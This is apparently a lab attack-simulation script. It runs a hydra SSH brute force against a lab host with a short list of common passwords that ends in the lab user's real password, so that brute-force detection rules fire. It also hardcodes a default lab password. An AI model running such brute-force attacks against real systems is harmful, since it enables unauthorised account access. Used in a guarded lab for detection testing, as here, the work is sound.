#!/usr/bin/env bash
# Scenario 03 - SSH brute force against web01, ending in a correct guess.
# ATT&CK: T1110.001 then T1078. Should fire MS-004 (>=10 failures) and MS-005
# (failures then a success). The wordlist's LAST entry is labuser's real password,
# so the run ends with a successful login - exactly what MS-005 correlates.
HERE="$(cd "$(dirname "$0")" && pwd)"; . "$HERE/_lab_guard.sh"
assert_on_kali
TARGET="${1:-$WEB01}"; require_lab_target "$TARGET"

# labuser's real password lives in lab/.env (LABUSER_PASSWORD). Passed in by the
# host runner as $REAL_PW; falls back to the lab default if run by hand.
REAL_PW="${REAL_PW:-Sunshine2026}"

WL=$(mktemp)
printf '%s\n' password 123456 admin letmein root toor qwerty welcome monkey dragon \
  football iloveyou abc123 sunshine princess "$REAL_PW" > "$WL"

banner "hydra SSH brute force of labuser@$TARGET (16 guesses, correct one last)"
hydra -l labuser -P "$WL" -t 4 -W 1 -o /tmp/hydra_web01.txt "ssh://$TARGET" || true
echo "--- hydra result:"; cat /tmp/hydra_web01.txt 2>/dev/null | grep -i host || true
rm -f "$WL"
banner "done - check MS-004 (brute force) and MS-005 (brute force + success)"
